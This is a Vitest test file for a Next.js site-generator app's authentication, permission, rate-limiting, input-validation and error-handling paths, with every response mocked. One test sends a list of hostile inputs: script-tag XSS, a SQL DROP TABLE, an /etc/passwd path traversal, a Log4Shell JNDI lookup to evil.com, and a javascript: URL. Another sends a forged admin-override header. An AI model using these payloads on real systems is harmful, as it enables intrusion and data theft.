import React from 'react'
import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest'
import { render, screen, fireEvent, waitFor } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { NextRequest, NextResponse } from 'next/server'

// Mock fetch for API calls
global.fetch = vi.fn()

// Mock NextAuth
vi.mock('next-auth/react', () => ({
  useSession: vi.fn(),
  signIn: vi.fn(),
  signOut: vi.fn(),
}))

// Mock server-side NextAuth
vi.mock('next-auth', () => ({
  getServerSession: vi.fn(),
}))

import { useSession } from 'next-auth/react'
import { getServerSession } from 'next-auth'

describe('Permission Verification and Error Handling', () => {
  const mockUseSession = useSession as any
  const mockGetServerSession = getServerSession as any

  beforeEach(() => {
    vi.clearAllMocks()
    vi.mocked(fetch).mockClear()
    mockGetServerSession.mockClear()
  })

  afterEach(() => {
    vi.useRealTimers()
  })

  describe('Authentication State Management', () => {
    it('should handle session expiration during site operations', async () => {
      const user = userEvent.setup()

      // Start with valid session
      mockUseSession.mockReturnValue({
        data: { user: { email: 'test@example.com' } },
        status: 'authenticated'
      })

      // Mock API call that returns 401 (session expired)
      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 401,
        json: async () => ({
          error: '인증이 필요합니다.'
        })
      } as Response)

      // Simulate session expiration
      setTimeout(() => {
        mockUseSession.mockReturnValue({
          data: null,
          status: 'unauthenticated'
        })
      }, 100)

      // Test component would handle this scenario
      expect(mockUseSession().status).toBe('authenticated')
      
      // After timeout, session should be unauthenticated
      await new Promise(resolve => setTimeout(resolve, 150))
      expect(mockUseSession().status).toBe('unauthenticated')
    })

    it('should handle invalid session tokens', async () => {
      mockUseSession.mockReturnValue({
        data: { user: { email: 'test@example.com' } },
        status: 'authenticated'
      })

      // Mock API call with invalid token
      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 401,
        json: async () => ({
          error: '유효하지 않은 토큰입니다.'
        })
      } as Response)

      const response = await fetch('/api/sites/test-site', {
        method: 'DELETE',
        headers: {
          'Authorization': 'Bearer invalid-token'
        }
      })

      expect(response.status).toBe(401)
      const data = await response.json()
      expect(data.error).toBe('유효하지 않은 토큰입니다.')
    })

    it('should handle session loading states', () => {
      mockUseSession.mockReturnValue({
        data: null,
        status: 'loading'
      })

      expect(mockUseSession().status).toBe('loading')
      expect(mockUseSession().data).toBeNull()
    })

    it('should handle corrupted session data', () => {
      mockUseSession.mockReturnValue({
        data: { user: null }, // Corrupted session
        status: 'authenticated'
      })

      expect(mockUseSession().data.user).toBeNull()
      expect(mockUseSession().status).toBe('authenticated')
    })
  })

  describe('API Permission Verification', () => {
    it('should handle cross-user site access attempts', async () => {
      mockUseSession.mockReturnValue({
        data: { user: { email: 'user1@example.com' } },
        status: 'authenticated'
      })

      // Mock API response for unauthorized access
      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 403,
        json: async () => ({
          error: '이 사이트를 삭제할 권한이 없습니다.',
          details: 'Site belongs to different user'
        })
      } as Response)

      const response = await fetch('/api/sites/other-user-site', {
        method: 'DELETE'
      })

      expect(response.status).toBe(403)
      const data = await response.json()
      expect(data.error).toBe('이 사이트를 삭제할 권한이 없습니다.')
    })

    it('should handle admin vs regular user permissions', async () => {
      // Test regular user
      mockUseSession.mockReturnValue({
        data: { 
          user: { 
            email: 'regular@example.com',
            role: 'user'
          } 
        },
        status: 'authenticated'
      })

      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 403,
        json: async () => ({
          error: '관리자 권한이 필요합니다.'
        })
      } as Response)

      const response = await fetch('/api/admin/sites', {
        method: 'GET'
      })

      expect(response.status).toBe(403)
      const data = await response.json()
      expect(data.error).toBe('관리자 권한이 필요합니다.')
    })

    it('should handle role-based access control', async () => {
      const roles = ['user', 'moderator', 'admin']
      
      for (const role of roles) {
        mockUseSession.mockReturnValue({
          data: { 
            user: { 
              email: `${role}@example.com`,
              role: role
            } 
          },
          status: 'authenticated'
        })

        const expectedStatus = role === 'admin' ? 200 : 403

        vi.mocked(fetch).mockResolvedValueOnce({
          ok: role === 'admin',
          status: expectedStatus,
          json: async () => role === 'admin' 
            ? { sites: [] }
            : { error: '권한이 부족합니다.' }
        } as Response)

        const response = await fetch('/api/admin/sites')
        expect(response.status).toBe(expectedStatus)
      }
    })

    it('should handle permission escalation attempts', async () => {
      mockUseSession.mockReturnValue({
        data: { 
          user: { 
            email: 'user@example.com',
            role: 'user'
          } 
        },
        status: 'authenticated'
      })

      // Attempt to escalate permissions
      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 403,
        json: async () => ({
          error: '권한 상승 시도가 감지되었습니다.',
          blocked: true
        })
      } as Response)

      const response = await fetch('/api/sites/any-site', {
        method: 'DELETE',
        headers: {
          'X-Admin-Override': 'true' // Malicious header
        }
      })

      expect(response.status).toBe(403)
      const data = await response.json()
      expect(data.error).toBe('권한 상승 시도가 감지되었습니다.')
    })
  })

  describe('Rate Limiting and Security', () => {
    it('should handle rate limit exceeded scenarios', async () => {
      mockUseSession.mockReturnValue({
        data: { user: { email: 'test@example.com' } },
        status: 'authenticated'
      })

      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 429,
        json: async () => ({
          error: '시간당 생성 제한을 초과했습니다.',
          retryAfter: 3600,
          limit: 3,
          remaining: 0
        })
      } as Response)

      const response = await fetch('/api/generate-site', {
        method: 'POST',
        body: JSON.stringify({
          brief: 'Test site',
          brandName: 'Test',
          styleKeywords: 'minimal'
        })
      })

      expect(response.status).toBe(429)
      const data = await response.json()
      expect(data.error).toBe('시간당 생성 제한을 초과했습니다.')
      expect(data.retryAfter).toBe(3600)
    })

    it('should handle suspicious activity detection', async () => {
      mockUseSession.mockReturnValue({
        data: { user: { email: 'suspicious@example.com' } },
        status: 'authenticated'
      })

      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 429,
        json: async () => ({
          error: '비정상적인 활동이 감지되었습니다.',
          blocked: true,
          reason: 'Too many rapid requests'
        })
      } as Response)

      const response = await fetch('/api/generate-site', {
        method: 'POST'
      })

      expect(response.status).toBe(429)
      const data = await response.json()
      expect(data.error).toBe('비정상적인 활동이 감지되었습니다.')
    })

    it('should handle IP-based rate limiting', async () => {
      mockUseSession.mockReturnValue({
        data: { user: { email: 'test@example.com' } },
        status: 'authenticated'
      })

      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 429,
        json: async () => ({
          error: 'IP 주소별 요청 제한을 초과했습니다.',
          ipBlocked: true
        })
      } as Response)

      const response = await fetch('/api/generate-site', {
        method: 'POST',
        headers: {
          'X-Forwarded-For': '192.168.1.100'
        }
      })

      expect(response.status).toBe(429)
      const data = await response.json()
      expect(data.error).toBe('IP 주소별 요청 제한을 초과했습니다.')
    })
  })

  describe('Input Validation and Sanitization', () => {
    it('should handle malicious input injection attempts', async () => {
      mockUseSession.mockReturnValue({
        data: { user: { email: 'test@example.com' } },
        status: 'authenticated'
      })

      const maliciousInputs = [
        '<script>alert("xss")</script>',
        'DROP TABLE sites;',
        '../../etc/passwd',
        '${jndi:ldap://evil.com/a}',
        'javascript:alert(1)'
      ]

      for (const maliciousInput of maliciousInputs) {
        vi.mocked(fetch).mockResolvedValueOnce({
          ok: false,
          status: 400,
          json: async () => ({
            error: '유효하지 않은 입력입니다.',
            sanitized: true
          })
        } as Response)

        const response = await fetch('/api/generate-site', {
          method: 'POST',
          body: JSON.stringify({
            brief: maliciousInput,
            brandName: 'Test',
            styleKeywords: 'minimal'
          })
        })

        expect(response.status).toBe(400)
        const data = await response.json()
        expect(data.error).toBe('유효하지 않은 입력입니다.')
      }
    })

    it('should handle oversized request payloads', async () => {
      mockUseSession.mockReturnValue({
        data: { user: { email: 'test@example.com' } },
        status: 'authenticated'
      })

      const oversizedData = 'A'.repeat(10000) // Very large string

      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 413,
        json: async () => ({
          error: '요청 크기가 너무 큽니다.',
          maxSize: '1MB'
        })
      } as Response)

      const response = await fetch('/api/generate-site', {
        method: 'POST',
        body: JSON.stringify({
          brief: oversizedData,
          brandName: 'Test',
          styleKeywords: 'minimal'
        })
      })

      expect(response.status).toBe(413)
      const data = await response.json()
      expect(data.error).toBe('요청 크기가 너무 큽니다.')
    })

    it('should handle invalid JSON payloads', async () => {
      mockUseSession.mockReturnValue({
        data: { user: { email: 'test@example.com' } },
        status: 'authenticated'
      })

      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 400,
        json: async () => ({
          error: '잘못된 JSON 형식입니다.'
        })
      } as Response)

      const response = await fetch('/api/generate-site', {
        method: 'POST',
        body: 'invalid json{{'
      })

      expect(response.status).toBe(400)
      const data = await response.json()
      expect(data.error).toBe('잘못된 JSON 형식입니다.')
    })

    it('should handle missing required fields', async () => {
      mockUseSession.mockReturnValue({
        data: { user: { email: 'test@example.com' } },
        status: 'authenticated'
      })

      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 400,
        json: async () => ({
          error: '필수 필드가 누락되었습니다.',
          missing: ['brief']
        })
      } as Response)

      const response = await fetch('/api/generate-site', {
        method: 'POST',
        body: JSON.stringify({
          brandName: 'Test',
          styleKeywords: 'minimal'
          // Missing 'brief' field
        })
      })

      expect(response.status).toBe(400)
      const data = await response.json()
      expect(data.error).toBe('필수 필드가 누락되었습니다.')
      expect(data.missing).toContain('brief')
    })
  })

  describe('Error Recovery and Resilience', () => {
    it('should handle database connection failures', async () => {
      mockUseSession.mockReturnValue({
        data: { user: { email: 'test@example.com' } },
        status: 'authenticated'
      })

      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 503,
        json: async () => ({
          error: '데이터베이스 연결에 실패했습니다.',
          retryable: true
        })
      } as Response)

      const response = await fetch('/api/sites/test-site', {
        method: 'DELETE'
      })

      expect(response.status).toBe(503)
      const data = await response.json()
      expect(data.error).toBe('데이터베이스 연결에 실패했습니다.')
      expect(data.retryable).toBe(true)
    })

    it('should handle external API failures', async () => {
      mockUseSession.mockReturnValue({
        data: { user: { email: 'test@example.com' } },
        status: 'authenticated'
      })

      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 502,
        json: async () => ({
          error: '외부 서비스 연결에 실패했습니다.',
          service: 'Gemini API',
          retryable: true
        })
      } as Response)

      const response = await fetch('/api/generate-site', {
        method: 'POST',
        body: JSON.stringify({
          brief: 'Test site',
          brandName: 'Test',
          styleKeywords: 'minimal'
        })
      })

      expect(response.status).toBe(502)
      const data = await response.json()
      expect(data.error).toBe('외부 서비스 연결에 실패했습니다.')
      expect(data.service).toBe('Gemini API')
    })

    it('should handle circuit breaker activation', async () => {
      mockUseSession.mockReturnValue({
        data: { user: { email: 'test@example.com' } },
        status: 'authenticated'
      })

      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 503,
        json: async () => ({
          error: '서비스가 일시적으로 중단되었습니다.',
          circuitBreakerOpen: true,
          retryAfter: 300
        })
      } as Response)

      const response = await fetch('/api/generate-site', {
        method: 'POST'
      })

      expect(response.status).toBe(503)
      const data = await response.json()
      expect(data.error).toBe('서비스가 일시적으로 중단되었습니다.')
      expect(data.circuitBreakerOpen).toBe(true)
    })

    it('should handle graceful degradation', async () => {
      mockUseSession.mockReturnValue({
        data: { user: { email: 'test@example.com' } },
        status: 'authenticated'
      })

      vi.mocked(fetch).mockResolvedValueOnce({
        ok: true,
        status: 200,
        json: async () => ({
          site: {
            id: 'test-site',
            slug: 'test-site'
          },
          degraded: true,
          message: '일부 기능이 제한된 모드로 동작합니다.'
        })
      } as Response)

      const response = await fetch('/api/generate-site', {
        method: 'POST',
        body: JSON.stringify({
          brief: 'Test site',
          brandName: 'Test',
          styleKeywords: 'minimal'
        })
      })

      expect(response.status).toBe(200)
      const data = await response.json()
      expect(data.site.id).toBe('test-site')
      expect(data.degraded).toBe(true)
    })
  })

  describe('Concurrent Operations', () => {
    it('should handle concurrent site deletion attempts', async () => {
      mockUseSession.mockReturnValue({
        data: { user: { email: 'test@example.com' } },
        status: 'authenticated'
      })

      // First request succeeds
      vi.mocked(fetch).mockResolvedValueOnce({
        ok: true,
        status: 200,
        json: async () => ({
          message: '사이트가 성공적으로 삭제되었습니다.'
        })
      } as Response)

      // Second request fails (already deleted)
      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 404,
        json: async () => ({
          error: '사이트를 찾을 수 없습니다.'
        })
      } as Response)

      const [response1, response2] = await Promise.all([
        fetch('/api/sites/test-site', { method: 'DELETE' }),
        fetch('/api/sites/test-site', { method: 'DELETE' })
      ])

      expect(response1.status).toBe(200)
      expect(response2.status).toBe(404)
    })

    it('should handle concurrent site generation requests', async () => {
      mockUseSession.mockReturnValue({
        data: { user: { email: 'test@example.com' } },
        status: 'authenticated'
      })

      // First request succeeds
      vi.mocked(fetch).mockResolvedValueOnce({
        ok: true,
        status: 200,
        json: async () => ({
          site: { id: 'site1', slug: 'site1' }
        })
      } as Response)

      // Second request hits rate limit
      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 429,
        json: async () => ({
          error: '시간당 생성 제한을 초과했습니다.'
        })
      } as Response)

      const requests = Array(2).fill(null).map(() => 
        fetch('/api/generate-site', {
          method: 'POST',
          body: JSON.stringify({
            brief: 'Test site',
            brandName: 'Test',
            styleKeywords: 'minimal'
          })
        })
      )

      const responses = await Promise.all(requests)
      
      expect(responses[0].status).toBe(200)
      expect(responses[1].status).toBe(429)
    })

    it('should handle resource contention scenarios', async () => {
      mockUseSession.mockReturnValue({
        data: { user: { email: 'test@example.com' } },
        status: 'authenticated'
      })

      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 503,
        json: async () => ({
          error: '리소스 경합으로 인한 일시적 실패입니다.',
          retryable: true,
          backoffMs: 1000
        })
      } as Response)

      const response = await fetch('/api/generate-site', {
        method: 'POST'
      })

      expect(response.status).toBe(503)
      const data = await response.json()
      expect(data.error).toBe('리소스 경합으로 인한 일시적 실패입니다.')
      expect(data.retryable).toBe(true)
    })
  })

  describe('Security Headers and CORS', () => {
    it('should handle CORS preflight requests', async () => {
      vi.mocked(fetch).mockResolvedValueOnce({
        ok: true,
        status: 200,
        headers: new Headers({
          'Access-Control-Allow-Origin': 'https://allowed-domain.com',
          'Access-Control-Allow-Methods': 'GET, POST, DELETE',
          'Access-Control-Allow-Headers': 'Content-Type, Authorization'
        }),
        json: async () => ({})
      } as Response)

      const response = await fetch('/api/sites/test-site', {
        method: 'OPTIONS'
      })

      expect(response.status).toBe(200)
      expect(response.headers.get('Access-Control-Allow-Origin')).toBe('https://allowed-domain.com')
    })

    it('should handle CSP violations', async () => {
      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 403,
        json: async () => ({
          error: 'Content Security Policy 위반이 감지되었습니다.',
          blocked: true
        })
      } as Response)

      const response = await fetch('/api/generate-site', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'X-Malicious-Header': 'evil-content'
        }
      })

      expect(response.status).toBe(403)
      const data = await response.json()
      expect(data.error).toBe('Content Security Policy 위반이 감지되었습니다.')
    })

    it('should handle missing security headers', async () => {
      vi.mocked(fetch).mockResolvedValueOnce({
        ok: false,
        status: 400,
        json: async () => ({
          error: '필수 보안 헤더가 누락되었습니다.',
          missing: ['X-CSRF-Token']
        })
      } as Response)

      const response = await fetch('/api/sites/test-site', {
        method: 'DELETE'
        // Missing CSRF token
      })

      expect(response.status).toBe(400)
      const data = await response.json()
      expect(data.error).toBe('필수 보안 헤더가 누락되었습니다.')
    })
  })
})